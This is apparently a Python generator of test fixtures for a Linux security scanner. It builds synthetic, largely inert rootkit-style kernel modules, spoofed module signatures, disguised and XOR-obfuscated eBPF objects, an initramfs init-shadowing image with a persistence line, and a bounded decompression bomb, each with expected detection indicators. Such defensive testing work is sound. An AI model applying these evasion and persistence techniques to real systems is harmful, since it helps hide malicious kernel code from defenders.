    art_b = write_artifact(out_dir, "lkm/d3_03b_corrupt_pkcs7.ko", ko_b, "D3-03B", variant)
    art_b["sub_id"] = "D3-03B"
    art_b["failure_mode"] = "corrupted_truncated_pkcs7_der"

    # D3-03C: Integer-overflow sig_len (0xFFFFFFFF)
    dummy_sig = rng.randbytes(32)
    ko_c = append_module_signature(clean_base_ko, dummy_sig, override_sig_len=0xFFFFFFFF)
    art_c = write_artifact(out_dir, "lkm/d3_03c_siglen_overflow.ko", ko_c, "D3-03C", variant)
    art_c["sub_id"] = "D3-03C"
    art_c["failure_mode"] = "sig_len_integer_overflow_0xffffffff"

    # D3-03D: Mismatched vermagic (5.15.0-old vs expected 6.8.0-generic) with valid PKCS#7 trailer
    old_ver_ko = build_ko_clean_vendor(
        seed,
        variant,
        vermagic=MISMATCHED_VERMAGIC,
        mod_name="legacy_sensor",
        salt="d303d_old",
    )
    ko_d = append_module_signature(old_ver_ko, build_valid_pkcs7_der(old_ver_ko, rng))
    art_d = write_artifact(out_dir, "lkm/d3_03d_vermagic_mismatch.ko", ko_d, "D3-03D", variant)
    art_d["sub_id"] = "D3-03D"
    art_d["failure_mode"] = "vermagic_mismatch"

    return make_fixture_record(
        fid=fid,
        domain="lkm_ebpf",
        label="positive",
        variant=variant,
        artifacts=[art_a, art_b, art_c, art_d],
        expected_exit_codes=[1, 2],
        required_indicators=[
            "LKM_SIGNATURE_MISSING",
            "LKM_SIGNATURE_MALFORMED_PKCS7",
            "LKM_SIGNATURE_SIGLEN_OVERFLOW",
            "LKM_VERMAGIC_MISMATCH",
        ],
        expected_evidence={
            "D3-03A": {"has_sig_magic": False},
            "D3-03B": {"has_sig_magic": True, "sig_len": len(corrupt_der), "der_declared_len": 1024},
            "D3-03C": {"has_sig_magic": True, "sig_len_field": "0xFFFFFFFF"},
            "D3-03D": {"actual_vermagic": MISMATCHED_VERMAGIC.strip(), "expected_kernel": TARGET_KERNEL_RELEASE},
        },
    )


def gen_d3_04(out_dir: Path, seed: int, variant: str, shared_kos: Dict[str, bytes]) -> Dict[str, Any]:
    """Compressed rootkit .ko.zst, .ko.xz, .ko.gz paired with mock etc/modules-load.d/99-stealth.conf."""
    fid = "D3-04"
    mod_dir = f"lkm/d3_04_root/lib/modules/{TARGET_KERNEL_RELEASE}/extra"

    ko_ftrace = shared_kos["d3_01_ko"]
    ko_cred = shared_kos["d3_02_ko"]

    zst_bytes = zstd_compress(ko_ftrace, level=3)
    xz_bytes = xz_compress_crc32(ko_cred, preset=6)
    gz_bytes = gzip_compress(ko_ftrace, level=6)

    marker_line = f"# {make_marker_token(fid).decode('ascii')}\n" if variant == "A" else ""
    modules_load_conf = (
        f"{marker_line}"
        "# Persistent kernel module autoload entries\n"
        "stealth_ftrace\n"
        "stealth_cred\n"
        "stealth_kprobe\n"
    ).encode("utf-8")

    art_zst = write_artifact(
        out_dir, f"{mod_dir}/stealth_ftrace.ko.zst", zst_bytes, fid, variant,
        audit_extra_blobs=[("raw_ko", ko_ftrace)],
    )
    art_xz = write_artifact(
        out_dir, f"{mod_dir}/stealth_cred.ko.xz", xz_bytes, fid, variant,
        audit_extra_blobs=[("raw_ko", ko_cred)],
    )
    art_gz = write_artifact(
        out_dir, f"{mod_dir}/stealth_kprobe.ko.gz", gz_bytes, fid, variant,
        audit_extra_blobs=[("raw_ko", ko_ftrace)],
    )
    art_conf = write_artifact(
        out_dir, "lkm/d3_04_root/etc/modules-load.d/99-stealth.conf", modules_load_conf, fid, variant
    )

    return make_fixture_record(
        fid=fid,
        domain="lkm_ebpf",
        label="positive",
        variant=variant,
        artifacts=[art_zst, art_xz, art_gz, art_conf],
        expected_exit_codes=[1],
        required_indicators=[
            "LKM_COMPRESSED_WRAPPER_INSPECTED",
            "LKM_HOOK_SYMBOLS_FTRACE",
            "LKM_CRED_ESCALATION_PRIMITIVES",
            "PERSISTENCE_MODULES_LOAD_D_REF",
        ],
        expected_evidence={
            "root_dir": "lkm/d3_04_root",
            "codecs": ["zstd", "xz", "gzip"],
            "modules_load_conf": "lkm/d3_04_root/etc/modules-load.d/99-stealth.conf",
            "autoloaded_modules": ["stealth_ftrace", "stealth_cred", "stealth_kprobe"],
        },
    )


def gen_d3_05(out_dir: Path, seed: int, variant: str) -> Dict[str, Any]:
    """Valid ELF64 EM_BPF object with fentry/lsm sections & high-risk helpers (incl. dead-branch call 58)."""
    fid = "D3-05"
    bpf_bytes, meta = build_high_risk_bpf_object(fid, seed, variant, salt="primary")
    art = write_artifact(out_dir, "ebpf/d3_05_fentry_lsm_hook.bpf.o", bpf_bytes, fid, variant)
    return make_fixture_record(
        fid=fid,
        domain="lkm_ebpf",
        label="positive",
        variant=variant,
        artifacts=[art],
        expected_exit_codes=[1],
        required_indicators=[
            "BPF_OBJECT_DETECTED",
            "BPF_HIGH_RISK_ATTACH_SECTION",
            "BPF_HIGH_RISK_HELPER_CALL",
        ],
        expected_evidence=meta,
    )


def gen_d3_06(out_dir: Path, seed: int, variant: str) -> Dict[str, Any]:
    """Synthesized XDP/TC/cgroup EM_BPF object paired with systemd unit invoking bpftool prog load."""
    fid = "D3-06"
    rng = derive_rng(seed, fid, variant)

    # xdp/ingress_filter: calls bpf_xdp_adjust_head (44), returns XDP_PASS (2)
    xdp_code = b"".join([
        bpf_mov64_imm(2, 0),
        bpf_call(BPF_FUNC_XDP_ADJUST_HEAD),
        bpf_mov64_imm(0, 2),
        bpf_exit(),
    ])
    # tc/egress_filter: calls bpf_skb_store_bytes (9), returns TC_ACT_OK (0)
    tc_code = b"".join([
        bpf_mov64_imm(2, 0),
        bpf_mov64_imm(3, 0),
        bpf_mov64_imm(4, 4),
        bpf_mov64_imm(5, 0),
        bpf_call(BPF_FUNC_SKB_STORE_BYTES),
        bpf_mov64_imm(0, 0),
        bpf_exit(),
    ])
    # cgroup/skb: calls bpf_ktime_get_ns (5), returns 1 (allow)
    cgroup_code = b"".join([
        bpf_call(BPF_FUNC_KTIME_GET_NS),
        bpf_mov64_imm(0, 1),
        bpf_exit(),
    ])

    comment = (make_marker_token(fid) + b"\x00") if variant == "A" else None
    map_bytes = struct.pack("<IIIIQ", 1, 4, 16, 256 + rng.randint(1, 127), 0) + b"\x00" * 8
    bpf_bytes = build_em_bpf_elf(
        prog_sections=[
            ("xdp/ingress_filter", "xdp_ingress_filter", xdp_code),
            ("tc/egress_filter", "tc_egress_filter", tc_code),
            ("cgroup/skb", "cgroup_skb_filter", cgroup_code),
        ],
        license_str="GPL",
        map_bytes=map_bytes,
        comment_bytes=comment,
    )

    marker_line = f"# {make_marker_token(fid).decode('ascii')}\n" if variant == "A" else ""
    systemd_unit = (
        f"{marker_line}"
        "[Unit]\n"
        "Description=Network Telemetry Packet Filter\n"
        "After=network-online.target\n\n"
        "[Service]\n"
        "Type=oneshot\n"
        "RemainAfterExit=yes\n"
        "ExecStart=/usr/sbin/bpftool prog load /usr/local/lib/bpf/net_telemetry.bpf.o /sys/fs/bpf/net_telemetry type xdp\n\n"
        "[Install]\n"
        "WantedBy=multi-user.target\n"
    ).encode("utf-8")

    art_bpf = write_artifact(
        out_dir, "ebpf/d3_06_root/usr/local/lib/bpf/net_telemetry.bpf.o", bpf_bytes, fid, variant
    )
    art_unit = write_artifact(
        out_dir, "ebpf/d3_06_root/etc/systemd/system/net-telemetry.service", systemd_unit, fid, variant
    )
    return make_fixture_record(
        fid=fid,
        domain="lkm_ebpf",
        label="positive",
        variant=variant,
        artifacts=[art_bpf, art_unit],
        expected_exit_codes=[1],
        required_indicators=[
            "BPF_OBJECT_DETECTED",
            "BPF_NETWORK_FILTER_SECTION",
            "PERSISTENCE_BPF_LOADER_UNIT",
        ],
        expected_evidence={
            "root_dir": "ebpf/d3_06_root",
            "program_sections": ["xdp/ingress_filter", "tc/egress_filter", "cgroup/skb"],
            "helper_ids": [BPF_FUNC_XDP_ADJUST_HEAD, BPF_FUNC_SKB_STORE_BYTES, BPF_FUNC_KTIME_GET_NS],
            "systemd_unit": "ebpf/d3_06_root/etc/systemd/system/net-telemetry.service",
            "bpftool_target": "/usr/local/lib/bpf/net_telemetry.bpf.o",
        },
    )


def gen_d3_07(out_dir: Path, seed: int, variant: str) -> Dict[str, Any]:
    """
    Disguised & Embedded EM_BPF objects (2 sub-artifacts):
      - D3-07A: Extension-spoofed EM_BPF saved as var/cache/fontconfig/8f2a.cache-7
      - D3-07B: Real compiled user-space ELF64 executable (gcc -O2 -s) with complete
                high-risk EM_BPF ELF embedded verbatim inside .rodata (libbpf skeleton style)
    """
    fid = "D3-07"

    # D3-07A: Extension-spoofed EM_BPF
    bpf_a, meta_a = build_high_risk_bpf_object("D3-07A", seed, variant, salt="spoofed")
    art_a = write_artifact(
        out_dir,
        "ebpf/d3_07_root/var/cache/fontconfig/8f2a.cache-7",
        bpf_a,
        "D3-07A",
        variant,
    )
    art_a["sub_id"] = "D3-07A"

    # D3-07B: Compiled user-space ELF64 executable with embedded EM_BPF in .rodata
    bpf_b, meta_b = build_high_risk_bpf_object("D3-07B", seed, variant, salt="embedded")
    hex_elems = ", ".join(f"0x{b:02x}" for b in bpf_b)
    c_src = f"""
#include <stdint.h>
#include <stddef.h>

static const unsigned char embedded_bpf_skel[{len(bpf_b)}]
    __attribute__((used, section(".rodata"), aligned(8))) = {{
    {hex_elems}
}};

static volatile uint64_t sink_acc = 0;

int main(int argc, char **argv) {{
    if (argc == 0x7fffffff && argv == NULL) {{
        uint64_t acc = 0;
        for (size_t i = 0; i < sizeof(embedded_bpf_skel); i++) {{
            acc = (acc * 131U) ^ embedded_bpf_skel[i];
        }}
        sink_acc = acc;
    }}
    return 0;
}}
"""
    with tempfile.TemporaryDirectory(prefix="skel_") as td:
        td_path = Path(td)
        (td_path / "loader.c").write_text(c_src, encoding="utf-8")
        run_cmd(
            [
                "gcc",
                "-O2",
                "-s",
                "-fno-ident",
                "-Wl,--build-id=none",
                f"-frandom-seed=kseed_d307b_{seed}_{variant}",
                "loader.c",
                "-o",
                "loader",
            ],
            cwd=td_path,
        )
        loader_bytes = (td_path / "loader").read_bytes()

    embed_off = loader_bytes.find(bpf_b)
    if embed_off < 0:
        raise RuntimeError("D3-07B build verification failed: embedded EM_BPF object not found verbatim in ELF binary!")

    art_b = write_artifact(
        out_dir,
        "ebpf/d3_07b_libbpf_skeleton",
        loader_bytes,
        "D3-07B",
        variant,
        executable=True,
    )
    art_b["sub_id"] = "D3-07B"

    return make_fixture_record(
        fid=fid,
        domain="lkm_ebpf",
        label="positive",
        variant=variant,
        artifacts=[art_a, art_b],
        expected_exit_codes=[1],
        required_indicators=[
            "BPF_DISGUISED_EXTENSION",
            "BPF_EMBEDDED_IN_USER_ELF",
            "BPF_HIGH_RISK_HELPER_CALL",
        ],
        expected_evidence={
            "D3-07A": {
                "disguised_path": "ebpf/d3_07_root/var/cache/fontconfig/8f2a.cache-7",
                **meta_a,
            },
            "D3-07B": {
                "host_elf_path": "ebpf/d3_07b_libbpf_skeleton",
                "embedded_bpf_offset": embed_off,
                "embedded_bpf_size": len(bpf_b),
                "embedded_bpf_sha256": sha256_bytes(bpf_b),
                **meta_b,
            },
        },
    )


def gen_neg_04(out_dir: Path, seed: int, variant: str, shared_kos: Dict[str, bytes]) -> Dict[str, Any]:
    """Clean synthetic vendor .ko.zst (benign symbols, intree=Y, matching vermagic, valid PKCS#7 trailer)."""
    fid = "NEG-04"
    zst_bytes = shared_kos["clean_vendor_signed_zst"]
    raw_signed_ko = shared_kos["clean_vendor_signed_ko"]
    art = write_artifact(
        out_dir,
        "lkm/neg_04_vendor_hwmon.ko.zst",
        zst_bytes,
        fid,
        variant,
        audit_extra_blobs=[("raw_signed_ko", raw_signed_ko)],
    )
    return make_fixture_record(
        fid=fid,
        domain="lkm_ebpf",
        label="negative",
        variant=variant,
        artifacts=[art],
        expected_exit_codes=[0],
        required_indicators=[],
        expected_evidence={
            "codec": "zstd",
            "benign_symbols": ["pci_register_driver", "printk", "kmalloc", "kfree"],
            "modinfo_intree": "Y",
            "modinfo_vermagic": TARGET_VERMAGIC.strip(),
            "has_valid_pkcs7_trailer": True,
            "uncompressed_sha256": sha256_bytes(raw_signed_ko),
        },
        clamav_expected="clean",
    )


def gen_neg_05(out_dir: Path, seed: int, variant: str) -> Dict[str, Any]:
    """Clean observability EM_BPF object (tracepoint/sched/sched_switch + read-only helpers 5, 14, 130)."""
    fid = "NEG-05"
    rng = derive_rng(seed, fid, variant)

    # tracepoint/sched/sched_switch:
    #   call 5   (bpf_ktime_get_ns)
    #   call 14  (bpf_get_current_pid_tgid)
    #   r1 = 0; r2 = 0; r3 = 0; r4 = 0
    #   call 130 (bpf_ringbuf_output)
    #   r0 = 0; exit
    tp_code = b"".join([
        bpf_call(BPF_FUNC_KTIME_GET_NS),
        bpf_call(BPF_FUNC_GET_CURRENT_PID_TGID),
        bpf_mov64_imm(1, 0),
        bpf_mov64_imm(2, 0),
        bpf_mov64_imm(3, 0),
        bpf_mov64_imm(4, 0),
        bpf_call(BPF_FUNC_RINGBUF_OUTPUT),
        bpf_mov64_imm(0, 0),
        bpf_exit(),
    ])
    map_bytes = struct.pack("<IIIIQ", 27, 0, 0, 4096 * (1 + (rng.randint(0, 3))), 0) + b"\x00" * 8
    bpf_bytes = build_em_bpf_elf(
        prog_sections=[
            ("tracepoint/sched/sched_switch", "handle_sched_switch", tp_code),
        ],
        license_str="GPL",
        map_bytes=map_bytes,
    )
    art = write_artifact(out_dir, "ebpf/neg_05_clean_observability.bpf.o", bpf_bytes, fid, variant)
    return make_fixture_record(
        fid=fid,
        domain="lkm_ebpf",
        label="negative",
        variant=variant,
        artifacts=[art],
        expected_exit_codes=[0],
        required_indicators=[],
        expected_evidence={
            "e_machine": 247,
            "program_sections": ["tracepoint/sched/sched_switch"],
            "helper_ids": [
                BPF_FUNC_KTIME_GET_NS,
                BPF_FUNC_GET_CURRENT_PID_TGID,
                BPF_FUNC_RINGBUF_OUTPUT,
            ],
        },
        clamav_expected="clean",
    )


# ---------------------------------------------------------------------------
# Domain 6: Bounded CPIO Decompression Bombs — D6-04-CPIO
# ---------------------------------------------------------------------------

def gen_d6_04_cpio(out_dir: Path, seed: int, variant: str) -> Dict[str, Any]:
    """
    Bounded high-ratio cpio.gz & cpio.zst initramfs decompression bombs:
    ~16 MiB zero member inside valid newc CPIO compressed to <= ~17 KiB (ratio > 500:1).
    """
    fid = "D6-04-CPIO"
    payload_size = 16 * 1024 * 1024  # 16 MiB strictly bounded
    cpio_raw = build_cpio_newc([
        ("zeros.bin", 0o100644, b"\x00" * payload_size),
    ])
    uncompressed_len = len(cpio_raw)

    gz_bomb = gzip_compress(cpio_raw, level=9)
    zst_bomb = zstd_compress(cpio_raw, level=9)

    gz_ratio = round(uncompressed_len / len(gz_bomb), 1)
    zst_ratio = round(uncompressed_len / len(zst_bomb), 1)
    if gz_ratio <= 500.0 or zst_ratio <= 500.0:
        raise RuntimeError(
            f"D6-04-CPIO compression ratio unexpectedly low: gz={gz_ratio}:1, zst={zst_ratio}:1"
        )

    art_gz = write_artifact(out_dir, "resilience/d6_04_cpio_bomb.cpio.gz", gz_bomb, fid, variant)
    art_gz["sub_id"] = "D6-04-CPIO-GZ"
    art_gz["compression_ratio"] = gz_ratio

    art_zst = write_artifact(out_dir, "resilience/d6_04_cpio_bomb.cpio.zst", zst_bomb, fid, variant)
    art_zst["sub_id"] = "D6-04-CPIO-ZST"
    art_zst["compression_ratio"] = zst_ratio

    return make_fixture_record(
        fid=fid,
        domain="resilience",
        label="resilience",
        variant=variant,
        artifacts=[art_gz, art_zst],
        expected_exit_codes=[2, 1],
        required_indicators=[
            "RESILIENCE_DECOMPRESSION_RATIO_EXCEEDED",
            "INCOMPLETE_GAP",
        ],
        expected_evidence={
            "uncompressed_bytes": uncompressed_len,
            "gzip_compressed_bytes": len(gz_bomb),
            "gzip_ratio": gz_ratio,
            "zstd_compressed_bytes": len(zst_bomb),
            "zstd_ratio": zst_ratio,
        },
        clamav_expected="partial_or_skip",
    )


# ---------------------------------------------------------------------------
# Cycle 4 Adversarial Evaluation Fixtures (BYP4-01..BYP4-04)
# Strictly inert, unprivileged, marker-free (Variant B) parser stress tests
# ---------------------------------------------------------------------------

def gen_byp4_01(out_dir: Path, seed: int, variant: str) -> Dict[str, Any]:
    """
    BYP4-01 (Initramfs Shadowing Evasion):
    4-segment mixed-codec initramfs (uncompressed microcode + gzip + lz4 + zstd)
    where Segment 1 defines standard usrmerge symlinks (`bin -> usr/bin`, `init -> usr/bin/init`)
    and clean `usr/bin/init`, Segment 2 adds clean LZ4 metadata, and Segment 3
    uses leading `./bin/init` to shadow `usr/bin/init` through the usrmerge alias.
    """
    fid = "BYP4-01"
    rng = derive_rng(seed, fid, variant)

    seg0_raw = build_microcode_segment("intel", rng)

    clean_init = make_clean_init_script(TARGET_KERNEL_RELEASE)
    root_uuid = deterministic_uuid_str(rng)
    luks_uuid = deterministic_uuid_str(rng)
    fstab = f"UUID={root_uuid} / ext4 errors=remount-ro 0 1\n".encode("utf-8")
    initramfs_conf = b"MODULES=most\nBUSYBOX=auto\nCOMPRESS=zstd\n"
    crypttab = f"dm_crypt-0 UUID={luks_uuid} none luks,discard\n".encode("utf-8")

    seg1_entries: List[Tuple[str, int, bytes]] = [
        ("usr", 0o040755, b""),
        ("usr/bin", 0o040755, b""),
        ("usr/sbin", 0o040755, b""),
        ("usr/bin/sh", 0o100755, b"#!/bin/sh\nexit 0\n"),
        ("usr/bin/init", 0o100755, clean_init),
        ("bin", 0o120777, b"usr/bin"),
        ("sbin", 0o120777, b"usr/sbin"),
        ("init", 0o120777, b"usr/bin/init"),
        ("conf", 0o040755, b""),
        ("conf/initramfs.conf", 0o100644, initramfs_conf),
        ("etc", 0o040755, b""),
        ("etc/fstab", 0o100644, fstab),
        ("cryptroot", 0o040755, b""),
        ("cryptroot/crypttab", 0o100644, crypttab),
    ]
    seg1_cpio = build_cpio_newc(seg1_entries)
    seg1_gz = align4_nul(gzip_compress(seg1_cpio, level=6))

    # Segment 2: LZ4-frame clean distro metadata layer
    os_release = b'NAME="Linux"\nVERSION_ID="6.8"\nID=linux\n'
    seg2_cpio = build_cpio_newc([
        ("etc/os-release", 0o100644, os_release),
    ])
    seg2_comp, seg2_codec = lz4_frame_compress(seg2_cpio)
    seg2_aligned = align4_nul(seg2_comp)

    # Segment 3: Zstd layer shadowing usr/bin/init via leading `./bin/init` usrmerge alias
    marker_line = f"# {make_marker_token(fid).decode('ascii')}\n" if variant == "A" else ""
    shadow_init = (
        "#!/bin/sh\n"
        f"{marker_line}"
        "export PATH=/usr/bin:/usr/sbin:/bin:/sbin\n"
        "mount -t devtmpfs -o nosuid,mode=0755 udev /dev\n"
        "mount -t proc proc /proc\n"
        "mount -t sysfs sysfs /sys\n"
        "if false; then\n"
        "  cp /conf/stage_hook /root/etc/profile.d/early_check.sh\n"
        "fi\n"
        "exec switch_root /root /sbin/init\n"
    ).encode("utf-8")

    seg3_cpio = build_cpio_newc([
        ("./bin/init", 0o100755, shadow_init),
    ])
    seg3_zst = zstd_compress(seg3_cpio, level=3)

    image = seg0_raw + seg1_gz + seg2_aligned + seg3_zst
    art = write_artifact(
        out_dir,
        "initramfs/byp4_01_mixed_4seg_shadow.img",
        image,
        fid,
        variant,
        audit_extra_blobs=[
            ("seg0", seg0_raw),
            ("seg1_cpio", seg1_cpio),
            ("seg2_cpio", seg2_cpio),
            ("seg3_cpio", seg3_cpio),
        ],
    )
    return make_fixture_record(
        fid=fid,
        domain="adversarial_bypass",
        label="positive",
        variant=variant,
        artifacts=[art],
        expected_exit_codes=[1],
        required_indicators=[
            "INITRAMFS_MULTI_SEGMENT_SHADOWING",
            "INITRAMFS_INIT_MODIFIED",
        ],
        expected_evidence={
            "segment_count": 4,
            "segments": [
                {"index": 0, "codec": "uncompressed", "offset": 0, "length": len(seg0_raw)},
                {"index": 1, "codec": "gzip", "offset": len(seg0_raw), "length": len(seg1_gz)},
                {"index": 2, "codec": seg2_codec, "offset": len(seg0_raw) + len(seg1_gz), "length": len(seg2_aligned)},
                {"index": 3, "codec": "zstd", "offset": len(seg0_raw) + len(seg1_gz) + len(seg2_aligned), "length": len(seg3_zst)},
            ],
            "shadowed_path": "usr/bin/init",
            "alias_raw_path": "./bin/init",
            "original_segment": 1,
            "overriding_segment": 3,
            "clean_init_sha256": sha256_bytes(clean_init),
            "rogue_init_sha256": sha256_bytes(shadow_init),
        },
    )


def build_ko_byp4_02a(seed: int, variant: str) -> bytes:
    """
    Static ET_REL .ko avoiding direct register_ftrace_function / register_kprobe /
    kallsyms_lookup_name imports by referencing kallsyms_on_each_symbol,
    module_kallsyms_on_each_symbol, ftrace_modify_all_code, and security_add_hooks.
    """
    rng = derive_rng(seed, "BYP4-02A", variant, "ko")
    srcver = rng.randbytes(12).hex().upper()
    modinfo_entries = [
        "license=GPL",
        "intree=Y",
        f"vermagic={TARGET_VERMAGIC}",
        "description=Kernel symbol audit helper",
        "author=Kernel Subsystem Maintainer",
        f"srcversion={srcver}",
        "name=sym_audit_helper",
        "depends=",
    ]
    if variant == "A":
        modinfo_entries.append(f"alias={make_marker_token('BYP4-02A').decode('ascii')}")

    c_src = f"""
#include <stdint.h>
#include <stddef.h>

{make_modinfo_c(modinfo_entries)}

struct list_head {{ struct list_head *next, *prev; }};
struct mod_stub {{
    uint32_t state;
    struct list_head list;
    char name[56];
}};

struct mod_stub __this_module
    __attribute__((section(".gnu.linkonce.this_module"), used, aligned(64))) = {{
    .state = 0,
    .name = "sym_audit_helper",
}};

typedef int (*ksym_cb_t)(void *data, const char *name, unsigned long addr);
typedef int (*mksym_cb_t)(void *data, const char *name, void *mod, unsigned long addr);

extern int kallsyms_on_each_symbol(ksym_cb_t fn, void *data);
extern int module_kallsyms_on_each_symbol(const char *modname, mksym_cb_t fn, void *data);
extern void ftrace_modify_all_code(int command);
extern void security_add_hooks(void *hooks, int count, const char *lsm);

static int cb_k(void *data, const char *name, unsigned long addr) {{
    (void)data; (void)name; (void)addr;
    return 0;
}}

static int cb_m(void *data, const char *name, void *mod, unsigned long addr) {{
    (void)data; (void)name; (void)mod; (void)addr;
    return 0;
}}

static uint64_t lsm_hook_stub[2] = {{0, 0}};

int init_module(void) {{
    int rc = kallsyms_on_each_symbol(cb_k, NULL);
    rc |= module_kallsyms_on_each_symbol(NULL, cb_m, NULL);
    ftrace_modify_all_code(1);
    security_add_hooks(lsm_hook_stub, 1, "audit_lsm");
    return rc;
}}

void cleanup_module(void) {{
}}
"""
    return compile_synthetic_ko(c_src, seed_tag=f"kseed_byp402a_{seed}_{variant}")


def gen_byp4_02(out_dir: Path, seed: int, variant: str, shared_kos: Dict[str, bytes]) -> Dict[str, Any]:
    """
    BYP4-02 (LKM Stealth Evasion — 2 sub-artifacts):
      - BYP4-02A: .ko.zst using kallsyms_on_each_symbol + module_kallsyms_on_each_symbol +
                  ftrace_modify_all_code + security_add_hooks (avoiding register_ftrace_function
                  / register_kprobe / kallsyms_lookup_name) with valid PKCS#7 & intree=Y.
      - BYP4-02B: .ko.zst wrapping a valid ASN.1 DER SEQUENCE around a fake non-SignedData OID
                  (1.2.840.113549.1.7.99 instead of 1.2.840.113549.1.7.2) with id_type=1
                  (legacy PKEY_ID_X509 bypass) to spoof signature validation.
    """
    fid = "BYP4-02"
    rng = derive_rng(seed, fid, variant)

    # BYP4-02A: Dynamic/alternative hook primitives in signed intree .ko.zst
    ko_a_raw = build_ko_byp4_02a(seed, variant)
    ko_a_signed = append_module_signature(ko_a_raw, build_valid_pkcs7_der(ko_a_raw, rng))
    ko_a_zst = zstd_compress(ko_a_signed, level=3)
    art_a = write_artifact(
        out_dir,
        "lkm/byp4_02a_alt_hook_syms.ko.zst",
        ko_a_zst,
        "BYP4-02A",
        variant,
        audit_extra_blobs=[("ko_a_raw", ko_a_raw)],
    )
    art_a["sub_id"] = "BYP4-02A"

    # BYP4-02B: Valid ASN.1 DER SEQUENCE wrapping a fake OID (1.2.840.113549.1.7.99) with id_type=1
    base_clean = shared_kos["clean_vendor_unsigned_ko"]
    fake_oid = der_oid((1, 2, 840, 113549, 1, 7, 99))  # NOT SignedData (1.2.840.113549.1.7.2)
    fake_asn1_sig = der_seq([
        fake_oid,
        der_octet(rng.randbytes(64)),
    ])
    ko_b_signed = append_module_signature(base_clean, fake_asn1_sig, id_type=1)
    ko_b_zst = zstd_compress(ko_b_signed, level=3)
    art_b = write_artifact(
        out_dir,
        "lkm/byp4_02b_fake_oid_sig.ko.zst",
        ko_b_zst,
        "BYP4-02B",
        variant,
        audit_extra_blobs=[("ko_b_signed", ko_b_signed)],
    )
    art_b["sub_id"] = "BYP4-02B"

    return make_fixture_record(
        fid=fid,
        domain="adversarial_bypass",
        label="positive",
        variant=variant,
        artifacts=[art_a, art_b],
        expected_exit_codes=[1],
        required_indicators=[
            "LKM_KALLSYMS_RESOLUTION",
            "LKM_HOOK_SYMBOLS_FTRACE",
            "LKM_LSM_HOOK_TAMPER",
            "LKM_SIGNATURE_MALFORMED_PKCS7",
        ],
        expected_evidence={
            "BYP4-02A": {
                "alt_symbols": [
                    "kallsyms_on_each_symbol",
                    "module_kallsyms_on_each_symbol",
                    "ftrace_modify_all_code",
                    "security_add_hooks",
                ],
                "codec": "zstd",
            },
            "BYP4-02B": {
                "fake_oid_hex": "2a864886f70d010763",
                "id_type": 1,
                "sig_len": len(fake_asn1_sig),
                "codec": "zstd",
            },
        },
    )


def _compile_rodata_blob_elf(blob: bytes, sym_name: str, seed_tag: str) -> bytes:
    """Compile an inert ELF64 user-space binary embedding `blob` verbatim in `.rodata`."""
    hex_elems = ", ".join(f"0x{b:02x}" for b in blob)
    c_src = f"""
#include <stdint.h>
#include <stddef.h>

static const unsigned char {sym_name}[{len(blob)}]
    __attribute__((used, section(".rodata"), aligned(8))) = {{
    {hex_elems}
}};

static volatile uint64_t sink_val = 0;

int main(int argc, char **argv) {{
    if (argc == 0x7fffffff && argv == NULL) {{
        uint64_t acc = 0;
        for (size_t i = 0; i < sizeof({sym_name}); i++) {{
            acc = (acc * 131U) ^ {sym_name}[i];
        }}
        sink_val = acc;
    }}
    return 0;
}}
"""
    with tempfile.TemporaryDirectory(prefix="byp403_") as td:
        td_path = Path(td)
        (td_path / "loader.c").write_text(c_src, encoding="utf-8")
        run_cmd(
            [
                "gcc",
                "-O2",
                "-s",
                "-fno-ident",
                "-Wl,--build-id=none",
                f"-frandom-seed={seed_tag}",
                "loader.c",
                "-o",
                "loader",
            ],
            cwd=td_path,
        )
        return (td_path / "loader").read_bytes()


def gen_byp4_03(out_dir: Path, seed: int, variant: str) -> Dict[str, Any]:
    """
    BYP4-03 (Embedded & Obfuscated eBPF Evasion — 3 sub-artifacts):
      - BYP4-03A: User-space ELF64 loader embedding a single-byte XOR-obfuscated EM_BPF
                  object (`fmod_ret/__x64_sys_openat` + `bpf_probe_write_user` (36)) in `.rodata`.
      - BYP4-03B: Standalone EM_BPF `.bpf.o` placing `bpf_probe_write_user` (36) bytecode
                  inside a non-standard section `.text.hook` (without SHF_EXECINSTR) with
                  hidden attach target strings `fmod_ret/__x64_sys_openat` and `raw_tp/sys_enter`.
      - BYP4-03C: User-space ELF64 loader embedding a zlib level-3 (`0x78 0x5e`) compressed
                  EM_BPF object (`raw_tp/sys_enter` + `bpf_probe_write_user` (36)) in `.rodata`.
    """
    fid = "BYP4-03"
    rng = derive_rng(seed, fid, variant)

    # Common BPF bytecode calling bpf_probe_write_user (36) + dead-branch bpf_override_return (58)
    hook_code = b"".join([
        bpf_mov64_imm(1, 0),
        bpf_mov64_imm(2, 0),
        bpf_mov64_imm(3, 8),
        bpf_call(BPF_FUNC_PROBE_WRITE_USER),
        bpf_ja(1),
        bpf_call(BPF_FUNC_OVERRIDE_RETURN),
        bpf_mov64_imm(0, 0),
        bpf_exit(),
    ])
    comment_a = (make_marker_token("BYP4-03A") + b"\x00") if variant == "A" else None
    comment_b = (make_marker_token("BYP4-03B") + b"\x00") if variant == "A" else None
    comment_c = (make_marker_token("BYP4-03C") + b"\x00") if variant == "A" else None

    # BYP4-03A: Single-byte XOR obfuscated EM_BPF inside user ELF .rodata
    map_a = struct.pack("<IIIIQ", 2, 4, 8, 256 + rng.randint(1, 127), rng.getrandbits(32)) + b"\x00" * 8
    bpf_a = build_em_bpf_elf(
        prog_sections=[("fmod_ret/__x64_sys_openat", "hook_openat", hook_code)],
        license_str="GPL",
        map_bytes=map_a,
        comment_bytes=comment_a,
    )
    xor_key = rng.randint(0x21, 0xFE)
    xor_blob = bytes(b ^ xor_key for b in bpf_a)
    loader_a = _compile_rodata_blob_elf(xor_blob, "obf_bpf_table", f"kseed_byp403a_{seed}_{variant}")
    xor_off = loader_a.find(xor_blob)
    if xor_off < 0:
        raise RuntimeError("BYP4-03A verification failed: XOR blob not found in ELF .rodata")
    art_a = write_artifact(
        out_dir,
        "ebpf/byp4_03a_xor_rodata_loader",
        loader_a,
        "BYP4-03A",
        variant,
        executable=True,
        audit_extra_blobs=[("bpf_a_plain", bpf_a)],
    )
    art_a["sub_id"] = "BYP4-03A"

    # BYP4-03B: Standalone EM_BPF with custom section `.text.hook` (SHF_ALLOC only, no SHF_EXECINSTR)
    map_b = struct.pack("<IIIIQ", 2, 4, 8, 384 + rng.randint(1, 127), rng.getrandbits(32)) + b"\x00" * 8
    rodata_targets = b"fmod_ret/__x64_sys_openat\x00raw_tp/sys_enter\x00"
    bpf_b = build_em_bpf_elf(
        prog_sections=[(".text.hook", "custom_openat_entry", hook_code)],
        license_str="GPL",
        map_bytes=map_b,
        comment_bytes=comment_b,
        extra_sections=[(".rodata", 0x2, rodata_targets)],
